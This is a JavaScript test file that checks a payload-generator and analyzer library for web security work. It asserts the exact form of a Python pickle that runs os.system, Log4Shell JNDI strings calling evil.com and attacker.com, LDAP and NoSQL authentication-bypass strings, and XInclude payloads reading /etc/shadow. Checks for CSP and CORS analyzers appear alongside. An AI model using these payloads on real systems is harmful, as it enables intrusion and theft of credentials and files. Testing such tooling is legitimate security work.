// Correctness tests for the DESERIALIZATION + INJECTION payload area.
// Loads the lib exactly as the UI does (applyOperation with named params) via Vite SSR.
import { createServer } from 'vite';
import { webcrypto } from 'crypto';

// Polyfill browser APIs (same as test-operations.mjs)
Object.defineProperty(globalThis, 'crypto', { value: webcrypto, writable: true, configurable: true });
globalThis.window = { crypto: webcrypto };
globalThis.btoa = (s) => Buffer.from(s, 'binary').toString('base64');
globalThis.atob = (s) => Buffer.from(s, 'base64').toString('binary');

const server = await createServer({ server: { middlewareMode: true } });
const mod = await server.ssrLoadModule('./src/lib/index.js');
const { applyOperation } = mod;

let pass = 0, fail = 0;
const fails = [];
function check(name, got, expected) {
  const g = String(got), e = String(expected);
  if (g === e) pass++;
  else { fail++; fails.push(name); console.log(`FAIL ${name}\n   expected: ${e}\n   got:      ${g}`); }
}
function checkTrue(name, cond, detail = '') {
  if (cond) pass++;
  else { fail++; fails.push(name); console.log(`FAIL ${name} ${detail}`); }
}
const run = (id, input, params = {}) => applyOperation(id, input, params);

// ======================================================================
// 3. PHP serialized - exact standard string + round-trip
// ======================================================================
{
  const schema = '{"__class__":"User","props":{"name":"admin","isAdmin":true,"id":1}}';
  const expected = 'O:4:"User":3:{s:4:"name";s:5:"admin";s:7:"isAdmin";b:1;s:2:"id";i:1;}';
  const out = await run('php_serialized', schema, {});
  check('php_serialized exact object string', out, expected);

  // round-trip: parse back, re-serialize, must equal original serialized string
  const parsed = await run('php_unserialize_parse', expected, {});
  const reser = await run('php_serialized', parsed, {});
  check('php round-trip object', reser, expected);
}
// array
{
  const out = await run('php_serialized', '[1,"two",true]', {});
  check('php_serialized array', out, 'a:3:{i:0;i:1;i:1;s:3:"two";i:2;b:1;}');
  const reser = await run('php_serialized', await run('php_unserialize_parse', out, {}), {});
  check('php round-trip array', reser, out);
}
// scalars
check('php string multibyte (café=5 bytes)', await run('php_serialized', '"café"', {}), 's:5:"café";');
check('php int', await run('php_serialized', '42', {}), 'i:42;');
check('php bool false', await run('php_serialized', 'false', {}), 'b:0;');
check('php null', await run('php_serialized', 'null', {}), 'N;');
check('php empty string', await run('php_serialized', '""', {}), 's:0:"";');
// assoc array (plain object)
check('php assoc array', await run('php_serialized', '{"a":"b","c":1}', {}),
  'a:2:{s:1:"a";s:1:"b";s:1:"c";i:1;}');
// nested round-trip incl. array, null, bool, multibyte
{
  const schema = '{"__class__":"X","props":{"arr":[1,"two",false,null],"n":"café","nested":{"k":"v"}}}';
  const ser = await run('php_serialized', schema, {});
  const parsed = await run('php_unserialize_parse', ser, {});
  const reser = await run('php_serialized', parsed, {});
  check('php deep round-trip', reser, ser);
}
// parse produces readable JSON
{
  const parsed = await run('php_unserialize_parse', 'O:4:"User":1:{s:2:"id";i:7;}', {});
  const obj = JSON.parse(parsed);
  checkTrue('php parse __class__', obj.__class__ === 'User' && obj.props.id === 7, JSON.stringify(obj));
}

// ======================================================================
// 2. Python pickle - opcode structure + structural decode
// ======================================================================
{
  const out = await run('python_pickle_payload', '', { cmd: 'id' });
  const hex = String(out).match(/Hex:\s*([0-9a-f]+)/)[1];
  const bytes = Buffer.from(hex, 'hex');
  checkTrue('pickle begins with GLOBAL (0x63 c)', bytes[0] === 0x63, `first=${bytes[0]}`);
  checkTrue('pickle ends with STOP (0x2e .)', bytes[bytes.length - 1] === 0x2e, `last=${bytes[bytes.length - 1]}`);
  checkTrue('pickle has REDUCE (0x52 R)', bytes.includes(0x52));
  checkTrue('pickle has TUPLE (0x74 t)', bytes.includes(0x74));
  checkTrue('pickle has MARK (0x28 ()', bytes.includes(0x28));
  // structural: starts "cos\nsystem\n(" and the cmd appears quoted
  const ascii = bytes.toString('latin1');
  checkTrue('pickle GLOBAL os.system', ascii.startsWith("cos\nsystem\n("), ascii.slice(0, 20));
  checkTrue('pickle contains cmd', ascii.includes("'id'"), ascii);
  checkTrue('pickle STRING+TUPLE+REDUCE+STOP order', /\(S'id'\ntR\.$/.test(ascii), ascii);
}
// cmd from input when param omitted
{
  const out = await run('python_pickle_payload', 'whoami', {});
  const hex = String(out).match(/Hex:\s*([0-9a-f]+)/)[1];
  const ascii = Buffer.from(hex, 'hex').toString('latin1');
  checkTrue('pickle cmd from input', ascii.includes("'whoami'"), ascii);
}
// default cmd when nothing supplied
{
  const out = await run('python_pickle_payload', '', {});
  const hex = String(out).match(/Hex:\s*([0-9a-f]+)/)[1];
  const ascii = Buffer.from(hex, 'hex').toString('latin1');
  checkTrue('pickle default cmd id', ascii.includes("'id'"), ascii);
}
// cmd with a single quote is escaped
{
  const out = await run('python_pickle_payload', '', { cmd: "a'b" });
  const hex = String(out).match(/Hex:\s*([0-9a-f]+)/)[1];
  const ascii = Buffer.from(hex, 'hex').toString('latin1');
  checkTrue('pickle escapes quote', ascii.includes("'a\\'b'"), ascii);
}

// ======================================================================
// 1. Java serialized marker
// ======================================================================
{
  const out = String(await run('java_serialized_marker', '', {}));
  checkTrue('java marker base64 rO0ABQ==', out.includes('rO0ABQ=='), out);
  checkTrue('java marker hex aced0005', out.includes('aced0005'), out);
  checkTrue('java gadget URLDNS', out.includes('URLDNS'));
  checkTrue('java gadget CommonsCollections1', out.includes('CommonsCollections1'));
  checkTrue('java labels reference-only', /reference list only/i.test(out));
}
{
  const out = String(await run('java_serialized_marker', 'rO0ABXNyAApTZXJpYWxUZXN0', {}));
  checkTrue('java detect rO0 base64 blob', /Detected/i.test(out) && /base64/i.test(out), out);
}
{
  const out = String(await run('java_serialized_marker', 'aced0005737200', {}));
  checkTrue('java detect hex blob', /Detected/i.test(out), out);
}

// ======================================================================
// 4. JNDI / Log4Shell
// ======================================================================
{
  const out = String(await run('jndi_log4shell', 'evil.com', { host: 'evil.com', path: 'x', scheme: 'rmi' }));
  checkTrue('jndi rmi scheme present', out.includes('rmi://evil.com/x'), out);
  checkTrue('jndi base ${jndi:', out.includes('${jndi:'), out);
  checkTrue('jndi lower obfuscation', out.includes('${${lower:j}ndi'), out);
}
// defaults (params omitted, empty input)
{
  const out = String(await run('jndi_log4shell', '', {}));
  checkTrue('jndi default host+scheme', out.includes('ldap://attacker.com/a'), out);
}
// host from input
{
  const out = String(await run('jndi_log4shell', 'myhost.com', {}));
  checkTrue('jndi host from input', out.includes('ldap://myhost.com/a'), out);
}

// ======================================================================
// 5. LDAP injection
// ======================================================================
{
  // escaping ( ) * \ NUL  ->  \28\29\2a\5c\00
  const input = '()*\\\u0000';
  const out = String(await run('ldap_injection_encode', input, { variant: 'escape' }));
  checkTrue('ldap escapes ()*\\NUL', out.includes('\\28\\29\\2a\\5c\\00'), out);
}
{
  const out = String(await run('ldap_injection_encode', 'admin', {}));
  checkTrue('ldap bypass payloads present', out.includes('*)(uid=*))(|(uid=*'), out);
  checkTrue('ldap escaped value present (all)', /RFC 4515/.test(out), out);
}
{
  // individual char escapes
  const out = String(await run('ldap_injection_encode', '(', { variant: 'escape' }));
  checkTrue('ldap ( -> \\28', out.includes('\\28'), out);
}

// ======================================================================
// 6. NoSQL (Mongo) injection
// ======================================================================
{
  const out = String(await run('nosql_injection', 'email', { field: 'email', variant: 'all' }));
  checkTrue('nosql $ne null with field', out.includes('{"email": {"$ne": null}}'), out);
  checkTrue('nosql querystring form', out.includes('email[$ne]=1'), out);
  checkTrue('nosql $where', out.includes('"$where"'), out);
  checkTrue('nosql auth bypass', out.includes('{"username": {"$ne": null}, "password": {"$ne": null}}'), out);
}
{
  // field from input when param omitted
  const out = String(await run('nosql_injection', 'uid', {}));
  checkTrue('nosql field from input', out.includes('{"uid": {"$ne": null}}'), out);
}
{
  // default field when nothing supplied
  const out = String(await run('nosql_injection', '', {}));
  checkTrue('nosql default field username', out.includes('{"username": {"$ne": null}}'), out);
}

// ======================================================================
// 7. XInclude
// ======================================================================
{
  const out = String(await run('xinclude_payload', '', { host: 'evil.com', path: '/etc/shadow' }));
  checkTrue('xinclude namespace', out.includes('http://www.w3.org/2001/XInclude'), out);
  checkTrue('xinclude file read', out.includes('href="file:///etc/shadow"'), out);
  checkTrue('xinclude ssrf host', out.includes('href="http://evil.com/"'), out);
  checkTrue('xinclude php filter', out.includes('php://filter/convert.base64-encode'), out);
}
{
  // defaults
  const out = String(await run('xinclude_payload', '', {}));
  checkTrue('xinclude default file', out.includes('file:///etc/passwd'), out);
}

// ======================================================================
// 8. CSP Analyzer
// ======================================================================
{
  const policy = "default-src 'self'; script-src 'self' 'unsafe-inline' 'unsafe-eval' *; img-src data:";
  const out = String(await run('csp_analyzer', policy, {}));
  checkTrue('csp flags unsafe-inline', /unsafe-inline/.test(out) && /HIGH/.test(out), out);
  checkTrue('csp flags unsafe-eval', /unsafe-eval/.test(out), out);
  checkTrue('csp flags wildcard', /wildcard/.test(out), out);
  checkTrue('csp flags missing object-src', /object-src/.test(out), out);
  checkTrue('csp flags missing base-uri', /base-uri/.test(out), out);
}
{
  // header-name prefix stripped
  const out = String(await run('csp_analyzer', "Content-Security-Policy: default-src 'self'; object-src 'none'; base-uri 'self'; frame-ancestors 'none'", {}));
  checkTrue('csp clean policy minimal findings', !/unsafe-inline/.test(out), out);
}

// ======================================================================
// 9. CORS Analyzer
// ======================================================================
{
  const headers = 'Origin: https://evil.com\nAccess-Control-Allow-Origin: https://evil.com\nAccess-Control-Allow-Credentials: true';
  const out = String(await run('cors_analyzer', headers, {}));
  checkTrue('cors flags reflected-origin+credentials', /CRITICAL/.test(out) && /Reflected/i.test(out), out);
}
{
  const out = String(await run('cors_analyzer', 'Access-Control-Allow-Origin: *\nAccess-Control-Allow-Credentials: true', {}));
  checkTrue('cors flags wildcard+credentials', /CRITICAL/.test(out), out);
}
{
  const out = String(await run('cors_analyzer', 'Access-Control-Allow-Origin: null\nAccess-Control-Allow-Credentials: true', {}));
  checkTrue('cors flags null+credentials', /CRITICAL/.test(out) && /null/i.test(out), out);
}
{
  const out = String(await run('cors_analyzer', 'Access-Control-Allow-Origin: *', {}));
  checkTrue('cors wildcard no creds = medium', /MEDIUM/.test(out) && !/CRITICAL/.test(out), out);
}

console.log(`\n${'='.repeat(60)}`);
console.log(`PAYLOAD TESTS: ${pass} passed, ${fail} failed`);
if (fails.length) console.log('Failed: ' + fails.join(', '));
await server.close();
process.exit(fail > 0 ? 1 : 0);
